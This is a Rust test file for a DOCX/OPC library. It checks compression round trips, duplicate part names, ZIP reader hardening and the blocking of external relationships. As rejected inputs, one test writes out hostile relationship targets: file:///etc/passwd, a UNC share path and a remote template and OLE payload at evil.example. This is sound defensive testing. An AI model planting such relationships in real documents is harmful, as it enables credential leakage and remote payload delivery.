// SPDX-License-Identifier: MIT OR Apache-2.0
#![forbid(unsafe_code)]

use std::collections::BTreeMap;

use docx4_opc::{
    deflate_pure::{
        adler32_rfc1950, deflate_raw, deflate_zlib, inflate_raw_bounded, inflate_zlib_bounded,
    },
    zip_codec::{read_zip_archive, try_write_zip_archive, ZipOutEntry},
    EntryPayload, OpcError, OpcPackage, PackageLimits, RelStore,
};
use docx4_xml::XmlLimits;

#[test]
fn pure_rust_deflate_and_zlib_roundtrip_all_levels_and_reject_adler32_tampering() {
    let mut payload = Vec::with_capacity(90_000);
    for i in 0..3_000usize {
        payload.extend_from_slice(
            format!(
                "<w:p w14:paraId=\"{:08X}\"><w:r><w:t>Pure Rust RFC1951 한글 {}</w:t></w:r></w:p>",
                i,
                i % 17
            )
            .as_bytes(),
        );
    }
    for lvl in [0, 1, 3, 6, 9] {
        let raw_comp = deflate_raw(&payload, lvl).unwrap();
        let raw_dec = inflate_raw_bounded(&raw_comp, payload.len() + 64).unwrap();
        assert_eq!(raw_dec, payload);

        let z_comp = deflate_zlib(&payload, lvl).unwrap();
        let z_dec = inflate_zlib_bounded(&z_comp, payload.len() + 64).unwrap();
        assert_eq!(z_dec, payload);

        let mut tampered = z_comp.clone();
        let last = tampered.len() - 1;
        tampered[last] ^= 0x01;
        assert!(inflate_zlib_bounded(&tampered, payload.len() + 64).is_err());
    }
    assert_eq!(adler32_rfc1950(b"Wikipedia"), 0x11E6_0398);
    assert_eq!(
        inflate_raw_bounded(&deflate_raw(&payload, 6).unwrap(), 1024),
        Err(docx4_opc::FlateError::from(String::from("exceeded_cap")))
    );
}

fn stored_entry(name: &str, payload: &[u8]) -> ZipOutEntry {
    ZipOutEntry {
        name: String::from(name),
        method: 0,
        crc32: docx4_opc::crc32_ieee(payload),
        uncompressed_len: payload.len() as u64,
        compressed: payload.to_vec(),
    }
}

#[test]
fn open_rejects_exact_and_ascii_case_insensitive_duplicate_part_names() {
    let ct = br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#;
    let variants: [(&str, &str); 4] = [
        ("word/document.xml", "word/document.xml"),
        ("word/document.xml", "word/Document.xml"),
        ("word/media/image1.PNG", "WORD/media/image1.png"),
        ("customXml/item1.xml", "customxml/ITEM1.XML"),
    ];
    for (first, second) in variants {
        let zip = try_write_zip_archive(&[
            stored_entry("[Content_Types].xml", ct),
            stored_entry(first, b"<a/>"),
            stored_entry(second, b"<b/>"),
        ])
        .unwrap();
        for limits in [
            PackageLimits::default(),
            PackageLimits::word_reader_compatible(),
        ] {
            let err = OpcPackage::open(&zip, &limits).unwrap_err();
            assert!(
                matches!(&err, OpcError::DuplicatePartName(name) if name.eq_ignore_ascii_case(second)),
                "{first} vs {second}: unexpected {err:?}"
            );
        }
    }

    let distinct = try_write_zip_archive(&[
        stored_entry("[Content_Types].xml", ct),
        stored_entry("word/document.xml", b"<a/>"),
        stored_entry("word/document2.xml", b"<b/>"),
    ])
    .unwrap();
    assert_eq!(
        OpcPackage::open(&distinct, &PackageLimits::default())
            .unwrap()
            .entries
            .len(),
        3
    );
}

#[test]
fn lenient_salvage_keeps_first_of_case_colliding_entries_with_warning() {
    use docx4_opc::lenient_recover::{open_package_lenient, RecoveryIssueKind};
    let zip = try_write_zip_archive(&[
        stored_entry("word/document.xml", b"<w:document xmlns:w=\"urn:w\"/>"),
        stored_entry("WORD/DOCUMENT.XML", b"<evil/>"),
    ])
    .unwrap();
    let outcome = open_package_lenient(&zip, &PackageLimits::default()).unwrap();
    assert!(outcome.used_local_header_salvage);
    assert_eq!(
        outcome.package.part_bytes("word/document.xml"),
        Some(&b"<w:document xmlns:w=\"urn:w\"/>"[..])
    );
    assert!(outcome
        .package
        .entries
        .keys()
        .all(|k| !k.eq_ignore_ascii_case("WORD/DOCUMENT.XML") || k == "word/document.xml"));
    assert!(outcome
        .warnings
        .iter()
        .any(|w| w.kind == RecoveryIssueKind::DuplicateEntrySkipped));
}

#[test]
fn word_reader_compatible_allows_https_images_but_blocks_file_unc_and_template_ssrf() {
    let limits = XmlLimits::default();
    let https_img = br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://cdn.example.org/banner.png" TargetMode="External"/></Relationships>"#;
    assert!(RelStore::parse_rels_xml_with_opts(
        "word/_rels/document.xml.rels",
        https_img,
        &limits,
        false
    )
    .is_err());
    assert!(RelStore::parse_rels_xml_with_opts(
        "word/_rels/document.xml.rels",
        https_img,
        &limits,
        true
    )
    .is_ok());

    for forbidden in [
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="file:///etc/passwd" TargetMode="External"/></Relationships>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="\\10.0.0.5\share\leak.png" TargetMode="External"/></Relationships>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/></Relationships>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="https://evil.example/obj.bin" TargetMode="External"/></Relationships>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/subDocument" Target="https://evil.example/sub.docx" TargetMode="External"/></Relationships>"#,
    ] {
        let res = RelStore::parse_rels_xml_with_opts(
            "word/_rels/document.xml.rels",
            forbidden.as_bytes(),
            &limits,
            true,
        );
        assert!(
            matches!(res, Err(OpcError::ForbiddenExternalRelationship { .. })),
            "expected SSRF block under word_reader_compatible for {}",
            forbidden
        );
    }
}

#[test]
fn zip_reader_rejects_lfh_cd_mismatch_overlapping_entries_encrypted_gpbf_and_trailing_eocd_garbage()
{
    let entries = vec![
        ZipOutEntry {
            name: String::from("a.xml"),
            method: 0,
            crc32: docx4_opc::crc32_ieee(b"<a/>"),
            uncompressed_len: 4,
            compressed: b"<a/>".to_vec(),
        },
        ZipOutEntry {
            name: String::from("b.xml"),
            method: 0,
            crc32: docx4_opc::crc32_ieee(b"<b/>"),
            uncompressed_len: 4,
            compressed: b"<b/>".to_vec(),
        },
    ];
    let valid_zip = try_write_zip_archive(&entries).unwrap();
    assert_eq!(
        read_zip_archive(&valid_zip, &PackageLimits::default())
            .unwrap()
            .len(),
        2
    );

    let mut trailing_garbage = valid_zip.clone();
    trailing_garbage.extend_from_slice(b"EXTRA");
    assert_eq!(
        read_zip_archive(&trailing_garbage, &PackageLimits::default()).unwrap_err(),
        OpcError::NotAZipArchive
    );

    let mut encrypted_gpbf = valid_zip.clone();
    encrypted_gpbf[6] |= 0x01;
    assert!(matches!(
        read_zip_archive(&encrypted_gpbf, &PackageLimits::default()).unwrap_err(),
        OpcError::EncryptedZipEntryForbidden(_)
    ));

    let mut lfh_method_mismatch = valid_zip.clone();
    lfh_method_mismatch[8] = 8;
    assert_eq!(
        read_zip_archive(&lfh_method_mismatch, &PackageLimits::default()).unwrap_err(),
        OpcError::NotAZipArchive
    );

    let cd_second_lhoff_pos = valid_zip.len() - 22 - (46 + 5) + 42;
    let mut overlapping = valid_zip.clone();
    overlapping[cd_second_lhoff_pos..cd_second_lhoff_pos + 4].copy_from_slice(&0u32.to_le_bytes());
    assert_eq!(
        read_zip_archive(&overlapping, &PackageLimits::default()).unwrap_err(),
        OpcError::NotAZipArchive
    );
}

#[test]
fn single_buffer_entry_payload_preserves_roundtrip_without_duplicate_compressed_cache() {
    let mut pkg = OpcPackage {
        entries: BTreeMap::new(),
        rels: BTreeMap::new(),
        content_types: None,
    };
    pkg.update_part("word/document.xml", b"<w:document/>".to_vec())
        .unwrap();
    let zip = pkg.save().unwrap();
    let reopened = OpcPackage::open(&zip, &PackageLimits::default()).unwrap();
    match reopened.entries.get("word/document.xml").unwrap() {
        EntryPayload::CleanUncompressed { bytes, .. } => assert_eq!(bytes, b"<w:document/>"),
        EntryPayload::DirtyUncompressed(_) => {
            panic!("expected CleanUncompressed on freshly opened package")
        }
    }
}
